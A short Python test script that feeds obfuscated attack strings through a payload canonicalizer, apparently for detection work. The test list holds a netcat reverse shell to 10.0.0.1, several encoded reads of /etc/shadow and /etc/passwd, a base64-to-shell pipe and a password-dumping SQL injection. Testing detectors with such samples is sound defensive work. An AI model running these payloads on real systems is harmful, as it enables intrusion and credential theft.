"""Canonicalizer verification test suite."""

import sys
import os

sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "..")))
from ml_engine.features.canonicalizer import canonicalize_payload


def test_cases():
    cases = [
        "c'a't /e't'c/s'h'a'd'o'w",
        "\\x63\\x61\\x74 /etc/shadow",
        "echo 'Y2F0IC9ldGMvc2hhZG93' | base64 -d | sh",
        "${IFS}/bin/nc${IFS}-e${IFS}/bin/sh${IFS}10.0.0.1",
        "SELECT/**/id,password/**/FROM/**/users/**/WHERE/**/1=1;--",
        "%2e%2e%2f%2e%2e%2fetc%2fpasswd",
        "python3 -c \"import base64; exec(b64decode('Y2F0IC9ldGMvc2hhZG93'))\""
    ]

    print("==========================================================================================")
    print("                    Payload Canonicalizer Verification Suite                              ")
    print("==========================================================================================")
    for c in cases:
        norm, flags = canonicalize_payload(c)
        print(f"Original:      {c}")
        print(f"Canonicalized: {norm}")
        print(f"Flags:         {flags}\n")


if __name__ == "__main__":
    test_cases()
